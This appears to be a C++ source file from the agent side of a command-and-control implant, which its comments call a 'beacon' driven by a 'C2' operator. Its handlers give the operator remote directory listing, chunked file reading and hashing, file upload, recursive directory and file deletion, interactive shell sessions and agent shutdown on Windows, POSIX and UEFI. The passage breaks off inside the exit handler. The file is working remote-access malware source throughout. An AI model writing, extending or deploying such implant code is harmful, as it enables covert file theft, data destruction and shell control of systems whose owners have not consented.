#include "commands.h"
#include "memory.h"
#include "file.h"
#include "directory.h"
#include "directory_iterator.h"
#include "wire_listing.h"
#include "wire_file_commands.h"
#include "paged_listing.h"
#include "tree_delete.h"
#include "file_delete.h"
#include "path.h"
#include "string.h"
#include "math.h"
#include "logger.h"
#include "sha2.h"
#include "core/containers/vector.h"
#include "core/binary/binary_writer.h"
#include "system_info.h"
#include "shell.h"

// =============================================================================
// Wire helpers
// =============================================================================

// The widest path any handler decodes (its WCHAR directoryPath buffer).
constexpr USIZE MaxWirePathUnits = 2048;

// Decodes a NUL-terminated CHAR16 path from the command buffer into the
// handler's wide path buffer, normalizing separators. Returns false when the
// path does not fit the buffer — truncating it would silently target the
// WRONG directory, so the caller must refuse the command instead.
// The payload starts at an odd address (after [opcode][corrId]), so its units
// are read byte by byte into an aligned copy, never loaded in place.
static BOOL DecodeWirePath(PCHAR command, USIZE commandLength, WCHAR *widePath, USIZE widePathSize)
{
    if (commandLength < sizeof(CHAR16))
    {
        widePath[0] = L'\0';
        return false;
    }

    const UINT8 *bytes = (const UINT8 *)command;
    USIZE maxChar16 = commandLength / sizeof(CHAR16);
    USIZE wireLen = 0;
    while (wireLen < maxChar16 && (bytes[wireLen * 2] | bytes[wireLen * 2 + 1]) != 0)
        wireLen++;

    // Overflow check BEFORE converting: a wire path longer than the buffer
    // would be silently cut mid-component by Char16ToWide.
    if (wireLen >= widePathSize || wireLen >= MaxWirePathUnits)
    {
        widePath[0] = L'\0';
        return false;
    }

    CHAR16 units[MaxWirePathUnits];
    for (USIZE i = 0; i < wireLen; i++)
        units[i] = (CHAR16)(bytes[i * 2] | ((UINT16)bytes[i * 2 + 1] << 8));

    USIZE len = StringUtils::Char16ToWide(
        Span<const CHAR16>(units, wireLen),
        Span<WCHAR>(widePath, widePathSize));

    for (USIZE i = 0; i < len; ++i)
    {
        if (widePath[i] == L'\\' || widePath[i] == L'/')
            widePath[i] = (WCHAR)PATH_SEPARATOR;
    }
    return true;
}

// Maps an Error to the platform-INDEPENDENT code carried on the wire. Runtime
// errors already are platform-independent — their ErrorCodes value passes
// through unchanged. OS errors (the chain's root) are classified HERE, the
// only layer that knows which OS produced them, into the Fs_* CAUSE codes:
// consumers branch on a stable enum and never mirror per-OS code tables.
// The errno values named below agree on every POSIX target; one that differs
// per OS (ENOTEMPTY) is reported as the cause by the platform layer at the
// failure site instead. Unmapped OS errors degrade to the chain's outer
// failure-site code (e.g. Fs_OpenFailed) — still platform-independent, just
// less specific.
static UINT32 ClassifyError(const Error &error)
{
    switch (error.RootPlatform())
    {
    case Error::PlatformKind::Windows:
        switch (error.RootCode())
        {
        case 0xC0000022u: // STATUS_ACCESS_DENIED
            return Error::Fs_AccessDenied;
        case 0xC0000034u: // STATUS_OBJECT_NAME_NOT_FOUND
        case 0xC000003Au: // STATUS_OBJECT_PATH_NOT_FOUND
            return Error::Fs_PathNotFound;
        case 0xC0000101u: // STATUS_DIRECTORY_NOT_EMPTY
            return Error::Fs_DirectoryNotEmpty;
        case 0xC00000E6u: // STATUS_NO_SUCH_DEVICE
        case 0xC00000C0u: // STATUS_DEVICE_DOES_NOT_EXIST
        case 0xC00002B6u: // STATUS_DEVICE_REMOVED
        case 0xC000026Eu: // STATUS_VOLUME_DISMOUNTED
            return Error::Fs_DeviceGone;
        // HRESULTs from the COM/WPD layer. NTSTATUS warnings share the
        // 0x80000000 severity bit with HRESULT failures, but every NTSTATUS
        // case above is 0xC000xxxx — the two sets cannot collide.
        case 0x80070005u: // E_ACCESSDENIED
            return Error::Fs_AccessDenied;
        case 0x80070002u: // HRESULT_FROM_WIN32(ERROR_FILE_NOT_FOUND)
        case 0x80070003u: // HRESULT_FROM_WIN32(ERROR_PATH_NOT_FOUND)
        case 0x80070490u: // HRESULT_FROM_WIN32(ERROR_NOT_FOUND)
            return Error::Fs_PathNotFound;
        case 0x80070037u: // HRESULT_FROM_WIN32(ERROR_DEV_NOT_EXIST 55)
        case 0x8007048Fu: // HRESULT_FROM_WIN32(ERROR_DEVICE_NOT_CONNECTED 1167)
        case 0x80070651u: // HRESULT_FROM_WIN32(ERROR_DEVICE_REMOVED 1617)
            return Error::Fs_DeviceGone;
        default:
            break;
        }
        break;
    case Error::PlatformKind::Posix:
        switch (error.RootCode())
        {
        case 1:  // EPERM
        case 13: // EACCES
            return Error::Fs_AccessDenied;
        case 2:  // ENOENT
        case 20: // ENOTDIR
            return Error::Fs_PathNotFound;
        case 6:  // ENXIO
        case 19: // ENODEV
            return Error::Fs_DeviceGone;
        default:
            break;
        }
        break;
    case Error::PlatformKind::Uefi:
        switch (error.RootCode() & 0xFFFFu) // Error::Uefi truncates to the low 32 bits; EFI codes are EFI_ERROR(n)
        {
        case 15: // EFI_ACCESS_DENIED
            return Error::Fs_AccessDenied;
        case 14: // EFI_NOT_FOUND
            return Error::Fs_PathNotFound;
        default:
            break;
        }
        break;
    default:
        break;
    }
    return error.Code; // runtime failure-site code (platform-independent)
}

// Writes an error response carrying the failure's classification:
// [status:u32 = StatusError][errorCode:u32] (8 bytes), where errorCode is a
// platform-INDEPENDENT ErrorCodes value — an Fs_* cause code when the OS
// error is recognized, otherwise the failure-site code. Success responses
// are unaffected; older C2 parsers read the status word first and stop, so
// the extra tail is ignored by them — new C2s use it to classify the failure
// (access denied vs device removed vs path too long) instead of guessing.
static VOID WriteErrorDetailResponse(PPCHAR response, PUSIZE responseLength, const Error &error)
{
    PCHAR buffer = new CHAR[8];
    if (buffer == nullptr)
    {
        *response = nullptr;
        *responseLength = 0;
        return;
    }
    *response = buffer;
    *responseLength = 8;
    BinaryWriter writer{Span<UINT8>((UINT8 *)buffer, 8)};
    writer.Write<UINT32>(StatusCode::StatusError);
    writer.Write<UINT32>(ClassifyError(error));
}

// Writes a simple error response with the given status code. Always leaves
// room for the status word; if even this allocation fails, *response stays
// null and the dispatch loop's null-response guard handles it.
static VOID WriteErrorResponse(PPCHAR response, PUSIZE responseLength, StatusCode code)
{
    USIZE length = *responseLength;
    if (length < sizeof(UINT32))
        length = sizeof(UINT32);
    PCHAR buffer = new CHAR[length];
    if (buffer == nullptr)
    {
        *response = nullptr;
        *responseLength = 0;
        return;
    }
    *response = buffer;
    *responseLength = length;
    BinaryWriter writer{Span<UINT8>((UINT8 *)buffer, length)};
    writer.Write<UINT32>((UINT32)code);
}


// =============================================================================
// Command handlers
// =============================================================================

// Time encoding is per platform: Windows/WPD fill FILETIMEs, POSIX already
// carries unix seconds, UEFI sends zeros (unix kind, zero values).
#if defined(PLATFORM_WINDOWS)
constexpr ListingTimeEncoding ListingTimeKind = ListingTimeEncoding::ListingTime_FileTime;
#else
constexpr ListingTimeEncoding ListingTimeKind = ListingTimeEncoding::ListingTime_UnixSeconds;
#endif

// Lists a directory — page by page when it is too big for one reply. The
// request's block after the path says what to do: OPEN starts a listing and
// answers its first page, NEXT continues one by its cursor, CLOSE releases
// one. A directory that ENDS inside the OPEN's own page answers as the
// ordinary whole-directory frame; every other page carries the cursor the
// next request names and whether more entries follow (see paged_listing.h).
// The listing is closed here when it ends or fails, and by the panel's CLOSE
// when it stops reading one — there is no idle timer — or by the end of the
// session.
VOID Handle_GetDirectoryContentCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, Context *context)
{
    // The request's block is validated first, unit by unit from single bytes:
    // a request without a terminator, without a block, or with too few bytes
    // for the one it names is malformed — never a path error — and nothing is
    // decoded from a request that carries no whole path.
    ListingRequest request;
    if (!PagedListing::ParseRequest((const UINT8 *)command, commandLength, request))
    {
        LOG_ERROR("GetDirectoryContent: malformed request (block %u)", (UINT32)request.Block);
        WriteErrorDetailResponse(response, responseLength, Error(Error::Command_Invalid));
        return;
    }

    WCHAR directoryPath[2048];
    // Decoding path from command — a path that does not fit is rejected, never truncated
    if (!DecodeWirePath(command, commandLength, directoryPath, 2048))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Fs_PathTooLong));
        return;
    }

    // The panel left a listing before its end: release it and acknowledge.
    if (request.Block == ListingBlock::Close)
    {
        LOG_DEBUG("GetDirectoryContent: closing listing %016lx on %ws", request.Cursor, directoryPath);
        context->listingCursors.Close(request.Cursor);
        WriteErrorResponse(response, responseLength, StatusCode::StatusSuccess);
        return;
    }

    Result<ListingCursors::OpenListing, Error> listing = request.Block == ListingBlock::Open
        ? context->listingCursors.Open(directoryPath, PagedListing::ClampMaxEntries(request.MaxEntries))
        : context->listingCursors.Find(request.Cursor);
    if (!listing)
    {
        LOG_ERROR("GetDirectoryContent: cannot list %ws: %e", directoryPath, listing.Error());
        WriteErrorDetailResponse(response, responseLength, listing.Error());
        return;
    }
    const ListingCursors::OpenListing open = listing.Value();
    LOG_INFO("GetDirectoryContent: %ws (%s)", directoryPath,
             request.Block == ListingBlock::Open ? "open" : "next");

    // One page: it stops at the entry count the panel asked for, its byte
    // ceiling, or the time budget — after at least one entry. A REAL iteration
    // failure (volume dismounted, access revoked mid-scan, unreadable entry)
    // surfaces as an error response, never as a truncated success: nothing is
    // answered from a half page, and the listing is closed.
    Buffer<CHAR> packet;
    ListingLimits limits;
    Result<ListingPage, Error> page = PagedListing::WritePage(
        *open.Iterator, open.MaxEntries, open.Cursor, ListingTimeKind, limits, packet);
    if (!page)
    {
        LOG_ERROR("Directory page failed on %ws: %e", directoryPath, page.Error());
        context->listingCursors.Close(open.Cursor);
        WriteErrorDetailResponse(response, responseLength, page.Error());
        return;
    }
    const ListingPage written = page.Value();
    if (!written.HasMore)
    {
        // The directory ended inside this page: the listing is done.
        context->listingCursors.Close(open.Cursor);
    }

    // A directory that ended inside the OPEN's own page IS the whole listing:
    // answer the ordinary frame (format word 3), so nothing streams for an
    // ordinary folder and every reader of a complete listing parses it unchanged.
    if (!written.HasMore && request.Block == ListingBlock::Open)
        PagedListing::CompactToWholeListing(packet);

    USIZE encodedSize = packet.Size; // Release() zeroes Size — capture before handoff
    *response = packet.Release();
    *responseLength = encodedSize;
    LOG_INFO("Directory content retrieved: %u entries on %ws (%s)", written.Count, directoryPath,
             written.HasMore ? "more follow" : "end of directory");
}

VOID Handle_GetFileContentCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, [[maybe_unused]] Context *context)
{
    LOG_INFO("Handling GetFileContentCommand.");
    // Validate the wire layout [readCount:u64][offset:u64][path:CHAR16..NUL]
    // before reading it — a truncated command must not be dereferenced.
    USIZE pathOffset = sizeof(UINT64) + sizeof(UINT64);
    if (commandLength < pathOffset + sizeof(CHAR16))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Command_Invalid));
        return;
    }
    // Getting parameters from command buffer: read count, offset and file path
    UINT64 readCount = *(PUINT64)(command);
    UINT64 offset = *(PUINT64)(command + sizeof(UINT64));
    if (readCount > FILE_COMMAND_MAX_CHUNK_SIZE)
        readCount = FILE_COMMAND_MAX_CHUNK_SIZE; // defend the beacon heap from a hostile/large request
    LOG_INFO("Reading file content with offset: %llu and count: %llu.", offset, readCount);

    WCHAR filePath[2048];
    if (!DecodeWirePath(command + pathOffset, commandLength - pathOffset, filePath, 2048))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Fs_PathTooLong));
        return;
    }
    LOG_INFO("GetFileContent: %ws offset=%llu count=%llu", filePath, offset, readCount);

    auto openResult = File::Open(filePath, File::ModeRead);
    if (!openResult)
    {
        WriteErrorDetailResponse(response, responseLength, openResult.Error());
        return;
    }
    LOG_INFO("File opened successfully: %ws", filePath);

    File &file = openResult.Value();
    auto setOffsetResult = file.SetOffset(offset);
    if (!setOffsetResult)
    {
        LOG_ERROR("Failed to set file offset: %llu, error: %e", offset, setOffsetResult.Error());
        WriteErrorDetailResponse(response, responseLength, setOffsetResult.Error());
        return;
    }

    // Read into a scratch buffer sized for the request; the response carries
    // exactly the bytes actually read (header [status][bytesRead] + data), so
    // a short read at EOF never ships trailing uninitialized heap memory.
    PUINT8 scratch = new UINT8[(USIZE)readCount + 1];
    if (scratch == nullptr)
    {
        LOG_ERROR("Failed to allocate the file read buffer for %llu bytes", readCount);
        *response = nullptr;
        *responseLength = 0;
        return;
    }

    auto readResult = file.Read(Span<UINT8>(scratch, (USIZE)readCount));
    if (!readResult)
    {
        LOG_ERROR("Failed to read file content, error: %e", readResult.Error());
        delete[] scratch;
        WriteErrorDetailResponse(response, responseLength, readResult.Error());
        return;
    }
    UINT64 bytesRead = readResult.Value();

    *responseLength = sizeof(UINT32) + sizeof(UINT64) + (USIZE)bytesRead;
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        LOG_ERROR("Failed to allocate the file content response for %llu bytes", bytesRead);
        *responseLength = 0;
        delete[] scratch;
        return;
    }

    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
    writer.Write<UINT64>(bytesRead);
    Memory::Copy(*response + sizeof(UINT32) + sizeof(UINT64), scratch, (USIZE)bytesRead);
    delete[] scratch;

    LOG_INFO("File content read successfully for %llu bytes requested, %llu bytes read", readCount, bytesRead);
}

// Computes the SHA-256 hash of a file chunk
VOID Handle_GetFileChunkHashCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, [[maybe_unused]] Context *context)
{
    LOG_INFO("Handling GetFileChunkHashCommand.");
    // Validate the wire layout [chunkSize:u64][offset:u64][path:CHAR16..NUL]
    USIZE hashPathOffset = sizeof(UINT64) + sizeof(UINT64);
    if (commandLength < hashPathOffset + sizeof(CHAR16))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Command_Invalid));
        return;
    }
    // Getting parameters from command buffer: chunk size, offset and file path
    UINT64 chunkSize = *(PUINT64)(command);
    UINT64 offset = *(PUINT64)(command + sizeof(UINT64));

    LOG_INFO("Computing file chunk hash with offset: %llu and chunk size: %llu.", offset, chunkSize);

    // Decoding file path from command buffer — reject instead of truncate
    WCHAR filePath[2048];
    if (!DecodeWirePath(command + hashPathOffset, commandLength - hashPathOffset, filePath, 2048))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Fs_PathTooLong));
        return;
    }
    LOG_INFO("GetFileChunkHash: %ws chunkSize=%llu offset=%llu", filePath, chunkSize, offset);

    auto openResult = File::Open(filePath, File::ModeRead);
    if (!openResult)
    {
        WriteErrorDetailResponse(response, responseLength, openResult.Error());
        return;
    }
    LOG_INFO("File opened successfully: %ws", filePath);

    File &file = openResult.Value();

    UINT64 bufferSize = Math::Min((UINT64)chunkSize, (UINT64)0xffff);
    PUINT8 buffer = new UINT8[bufferSize];
    if (buffer == nullptr)
    {
        LOG_ERROR("Failed to allocate the chunk read buffer (%llu bytes)", bufferSize);
        WriteErrorDetailResponse(response, responseLength, Error(Error::Fs_ReadFailed));
        return;
    }

    SHA256 sha256;
    UINT64 totalRead = 0;
    // Read file in small chunks and update the hash until we read the
    // requested count or reach the end of file. A read FAILURE is an error —
    // hashing what happened to be read so far would return a digest of a
    // truncated chunk as if it were valid, corrupting download verification.
    while (totalRead < chunkSize)
    {
        UINT64 bytesToRead = Math::Min(bufferSize, chunkSize - totalRead);
        LOG_INFO("Reading file chunk with offset: %llu and count: %llu.", offset + totalRead, bytesToRead);
        auto setOffsetResult = file.SetOffset(offset + totalRead);

        if (!setOffsetResult)
        {
            LOG_ERROR("Failed to set file offset: %llu, error: %e", offset + totalRead, setOffsetResult.Error());
            WriteErrorDetailResponse(response, responseLength, setOffsetResult.Error());
            delete[] buffer;
            return;
        }

        auto readResult = file.Read(Span<UINT8>(buffer, (USIZE)bytesToRead));
        if (!readResult)
        {
            LOG_ERROR("Failed to read file chunk at offset %llu, error: %e", offset + totalRead, readResult.Error());
            WriteErrorDetailResponse(response, responseLength, readResult.Error());
            delete[] buffer;
            return;
        }
        UINT32 bytesRead = readResult.Value();
        if (bytesRead == 0)
            break;
        sha256.Update(Span<const UINT8>(buffer, bytesRead));
        totalRead += bytesRead;
    }
    delete[] buffer;
    // Prepare the response buffer - writing status code and SHA-256 digest of the file chunk
    *responseLength = sizeof(UINT32) + SHA256_DIGEST_SIZE;
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        LOG_ERROR("Failed to allocate the chunk hash response");
        *responseLength = 0;
        return;
    }

    UINT8 digest[SHA256_DIGEST_SIZE];
    sha256.Final(Span<UINT8, SHA256_DIGEST_SIZE>(digest));

    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
    writer.WriteBytes(Span<const UINT8>(digest, SHA256_DIGEST_SIZE));
    LOG_INFO("GetFileChunkHash: hashed %llu bytes", (UINT64)totalRead);
}

// Writes one chunk to a file — the upload command. Request:
// [size:u64][offset:u64][mode:u8][path:CHAR16..NUL][data]. The mode is the
// File::Open flag set (write / append / create / truncate), so the C2 decides
// whether a missing file is created and an existing one is truncated; the
// data must be exactly `size` bytes — a mismatch is rejected, never clamped.
// Reply: [status:u32][bytesWritten:u64]. A short write answers with the real
// count; the C2 treats anything but the full chunk as a failure.
VOID Handle_PutFileContentCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, [[maybe_unused]] Context *context)
{
    Result<FileWriteRequest, Error> parsed = FileWriteRequest::Parse((const UINT8 *)command, commandLength);
    if (!parsed)
    {
        LOG_ERROR("PutFileContent: malformed request: %e", parsed.Error());
        WriteErrorDetailResponse(response, responseLength, parsed.Error());
        return;
    }
    const FileWriteRequest request = parsed.Value();

    // The data follows the terminator, so the decoder sees the path and stops there.
    WCHAR filePath[2048];
    if (!DecodeWirePath(command + request.PathOffset, commandLength - request.PathOffset, filePath, 2048))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Fs_PathTooLong));
        return;
    }
    LOG_INFO("PutFileContent: %ws offset=%llu size=%llu mode=0x%x", filePath, request.Offset, request.Size, (UINT32)request.Mode);

    auto openResult = File::Open(filePath, request.Mode);
    if (!openResult)
    {
        LOG_ERROR("PutFileContent: cannot open %ws: %e", filePath, openResult.Error());
        WriteErrorDetailResponse(response, responseLength, openResult.Error());
        return;
    }

    File &file = openResult.Value();
    // An append always lands at the end; every other mode writes where told.
    if (request.Offset > 0 && (request.Mode & File::ModeAppend) == 0)
    {
        auto setOffsetResult = file.SetOffset(request.Offset);
        if (!setOffsetResult)
        {
            LOG_ERROR("PutFileContent: cannot seek %ws to %llu: %e", filePath, request.Offset, setOffsetResult.Error());
            WriteErrorDetailResponse(response, responseLength, setOffsetResult.Error());
            return;
        }
    }

    // A zero-length chunk is a valid request: it is how an empty file is created.
    UINT32 bytesWritten = 0;
    if (request.DataLength > 0)
    {
        auto writeResult = file.Write(Span<const UINT8>((const UINT8 *)command + request.DataOffset, request.DataLength));
        if (!writeResult)
        {
            LOG_ERROR("PutFileContent: write of %llu bytes to %ws failed: %e", request.Size, filePath, writeResult.Error());
            WriteErrorDetailResponse(response, responseLength, writeResult.Error());
            return;
        }
        bytesWritten = writeResult.Value();
    }

    *responseLength = sizeof(UINT32) + sizeof(UINT64);
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        *responseLength = 0;
        return;
    }
    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
    writer.Write<UINT64>((UINT64)bytesWritten);
    LOG_INFO("PutFileContent: %llu of %llu bytes written at offset %llu", (UINT64)bytesWritten, request.Size, request.Offset);
}

// Creates one directory — a single level, a missing parent fails. Request:
// [path:CHAR16..NUL]. Reply: [status:u32]. A directory that already exists
// succeeds on every platform (mkdir -p's idempotence, one level at a time).
VOID Handle_CreateDirectoryCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, [[maybe_unused]] Context *context)
{
    // The frame is exactly one terminated path: a missing terminator or a
    // trailing byte names a shorter path than the one acted on.
    Result<PathRequest, Error> parsed = PathRequest::Parse((const UINT8 *)command, commandLength);
    if (!parsed)
    {
        WriteErrorDetailResponse(response, responseLength, parsed.Error());
        return;
    }
    WCHAR directoryPath[2048];
    if (!DecodeWirePath(command, parsed.Value().PathEnd, directoryPath, 2048))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Fs_PathTooLong));
        return;
    }
    LOG_INFO("CreateDirectory: %ws", directoryPath);

    Result<VOID, Error> created = Directory::Create(directoryPath);
    if (!created)
    {
        LOG_ERROR("CreateDirectory failed on %ws: %e", directoryPath, created.Error());
        WriteErrorDetailResponse(response, responseLength, created.Error());
        return;
    }
    WriteErrorResponse(response, responseLength, StatusCode::StatusSuccess);
}

// Deletes a directory — empty-only unless the request's flags ask for the
// whole tree. Request: [path:CHAR16..NUL][flags:u8], bit 0 = recursive.
// Reply: [status:u32][entriesDeleted:u32][failedEntries:u32]; when the root
// itself could not be removed the status is 1 and the cause code rides
// between status and counts, so the operator sees what a partial sweep did.
// A root that is itself a link is removed as the link; the walk never follows
// a link (see tree_delete.h).
VOID Handle_DeleteDirectoryCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, [[maybe_unused]] Context *context)
{
    Result<DeleteDirectoryRequest, Error> parsed = DeleteDirectoryRequest::Parse((const UINT8 *)command, commandLength);
    if (!parsed)
    {
        LOG_ERROR("DeleteDirectory: malformed request: %e", parsed.Error());
        WriteErrorDetailResponse(response, responseLength, parsed.Error());
        return;
    }
    const DeleteDirectoryRequest request = parsed.Value();

    WCHAR directoryPath[2048];
    if (!DecodeWirePath(command, request.PathEnd, directoryPath, 2048))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Fs_PathTooLong));
        return;
    }
    const BOOL recursive = (request.Flags & DeleteDirectoryRequest::Recursive) != 0;
    LOG_INFO("DeleteDirectory: %ws (%s)", directoryPath, recursive ? "recursive" : "empty-only");

    TreeDeleteStats stats = {0, 0};
    Result<VOID, Error> deleted = TreeDelete::Delete(directoryPath, recursive, stats);
    if (deleted)
        LOG_INFO("DeleteDirectory: removed %ws (%u entries, %u failed)", directoryPath, stats.EntriesDeleted, stats.Failed);
    else
        LOG_ERROR("DeleteDirectory left %ws in place: %e (%u entries deleted, %u failed)",
                  directoryPath, deleted.Error(), stats.EntriesDeleted, stats.Failed);

    *responseLength = sizeof(UINT32) * 3 + (deleted ? 0 : sizeof(UINT32));
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        *responseLength = 0;
        return;
    }
    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(deleted ? StatusCode::StatusSuccess : StatusCode::StatusError);
    if (!deleted)
        writer.Write<UINT32>(ClassifyError(deleted.Error()));
    writer.Write<UINT32>(stats.EntriesDeleted);
    writer.Write<UINT32>(stats.Failed);
}

// Deletes one file — or one link as itself. Request: [path:CHAR16..NUL].
// Reply: [status:u32]; a failure is [status=1][errorCode:u32]. A directory is
// refused (Fs_IsDirectory) before anything is touched — it has its own command,
// and EFI's delete would otherwise remove a non-empty tree (see file_delete.h).
VOID Handle_DeleteFileCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, [[maybe_unused]] Context *context)
{
    // Exactly one terminated path, nothing after it (see PathRequest).
    Result<PathRequest, Error> parsed = PathRequest::Parse((const UINT8 *)command, commandLength);
    if (!parsed)
    {
        WriteErrorDetailResponse(response, responseLength, parsed.Error());
        return;
    }
    WCHAR filePath[2048];
    if (!DecodeWirePath(command, parsed.Value().PathEnd, filePath, 2048))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Fs_PathTooLong));
        return;
    }
    LOG_INFO("DeleteFile: %ws", filePath);

    Result<VOID, Error> deleted = FileDelete::Delete(filePath);
    if (!deleted)
    {
        LOG_ERROR("DeleteFile failed on %ws: %e", filePath, deleted.Error());
        WriteErrorDetailResponse(response, responseLength, deleted.Error());
        return;
    }
    WriteErrorResponse(response, responseLength, StatusCode::StatusSuccess);
}

// Open (spawn) a shell. Request: (none). Response: [status:4][shellId:8].
// The beacon assigns the slot id (first free slot) and returns it; the C2 must
// reuse it for Read/Write/Close.
VOID Handle_OpenShellCommand([[maybe_unused]] PCHAR command, [[maybe_unused]] USIZE commandLength, PPCHAR response, PUSIZE responseLength, Context *context)
{
    LOG_INFO("Handling OpenShellCommand.");

    auto openResult = context->shellManager.Open();
    if (!openResult)
    {
        LOG_ERROR("Failed to open shell (error: %e)", openResult.Error());
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    ShellId shellId = openResult.Value();
    LOG_INFO("Shell opened, assigned id %llu", shellId);
    *responseLength = sizeof(UINT32) + sizeof(ShellId);
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        LOG_ERROR("Failed to allocate the OpenShell response");
        *responseLength = 0;
        return;
    }
    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
    writer.Write<ShellId>(shellId);
}

VOID Handle_WriteShellCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, Context *context)
{
    LOG_INFO("Handling WriteShellCommand.");

    if (commandLength < sizeof(ShellId))
    {
        LOG_ERROR("WriteShell: missing shell id");
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    ShellId shellId = 0;
    Memory::Copy(&shellId, command, sizeof(shellId));
    PCHAR input = command + sizeof(ShellId);
    USIZE inputLength = commandLength - sizeof(ShellId);

    Shell *shell = context->shellManager.Get(shellId);
    if (shell == nullptr)
    {
        LOG_ERROR("WriteShell: no open shell for id %llu", shellId);
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    // Trim for null terminator
    while (inputLength > 0 && input[inputLength - 1] == '\0')
        inputLength--;

    auto writeResult = shell->Write(input, inputLength);
    if (!writeResult)
    {
        LOG_ERROR("Failed to write command to shell (id %llu)", shellId);
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }
    LOG_INFO("Command written to shell (id %llu), bytes written: %llu", shellId, writeResult.Value());

    // Prepare the response buffer - writing status code
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        LOG_ERROR("Failed to allocate the WriteShell response");
        *responseLength = 0;
        return;
    }
    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
}

VOID Handle_ReadShellCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, Context *context)
{
    LOG_INFO("Handling ReadShellCommand.");

    if (commandLength < sizeof(ShellId))
    {
        LOG_ERROR("ReadShell: missing shell id");
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    ShellId shellId = 0;
    Memory::Copy(&shellId, command, sizeof(shellId));
    Shell *shell = context->shellManager.Get(shellId);
    if (shell == nullptr)
    {
        LOG_ERROR("ReadShell: no open shell for id %llu", shellId);
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    CHAR buffer[4096];
    auto readResult = shell->Read(buffer, sizeof(buffer));
    if (!readResult)
    {
        LOG_ERROR("Failed to read from shell (id %llu)", shellId);
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    // Construct the response with status code and the data read from the shell.
    // bytesRead includes the trailing NUL that StringUtils::Copy appends, so the
    // payload spans the shell output plus its terminator.
    USIZE bytesRead = readResult.Value() + 1;
    *responseLength += bytesRead;
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        LOG_ERROR("Failed to allocate the ReadShell response (%llu bytes)", bytesRead);
        *responseLength = 0;
        return;
    }
    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
    writer.WriteBytes(Span<const UINT8>((const UINT8 *)buffer, bytesRead - 1));
    writer.Write<UINT8>('\0');
}

VOID Handle_CloseShellCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, Context *context)
{
    LOG_INFO("Handling CloseShellCommand.");

    if (commandLength < sizeof(ShellId))
    {
        LOG_ERROR("CloseShell: missing shell id");
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    ShellId shellId = 0;
    Memory::Copy(&shellId, command, sizeof(shellId));
    context->shellManager.Close(shellId);
    LOG_INFO("Shell instance closed for id %llu", shellId);

    *responseLength = sizeof(UINT32);
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        LOG_ERROR("Failed to allocate the CloseShell response");
        *responseLength = 0;
        return;
    }
    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
}

// Exit - gracefully terminate the agent.
//
// Acknowledges the operator, then signals the main loop to tear down. The main
// loop sends this ACK, exits both of its while (!context.shouldExit) loops, and
// returns from start(); WebSocketClient is released when it goes out of scope, and
// Context::~Context frees any shell/screen-capture state before entry_point() calls
// ExitProcess(). No platform-specific code lives here: termination flows through
// the existing ExitProcess() abstraction, so this command is uniform across all
// targets (on UEFI, ExitProcess() maps to EfiResetShutdown and powers off).
VOID Handle_ExitCommand([[maybe_unused]] PCHAR command, [[maybe_unused]] USIZE commandLength, PPCHAR response, PUSIZE responseLength, Context *context)
{
    LOG_INFO("Handling ExitCommand: operator requested agent termination.");

    // Acknowledge so the operator knows the exit was received and will be honored.
    // The exit is honored even if the response allocation fails — the operator
    // just sees the null-response reconnect instead of an ACK.
    *responseLength = sizeof(UINT32);
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        LOG_ERROR("Failed to allocate the Exit response");
        *responseLength = 0;
        context->shouldExit = true;
        return;
    }
    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);

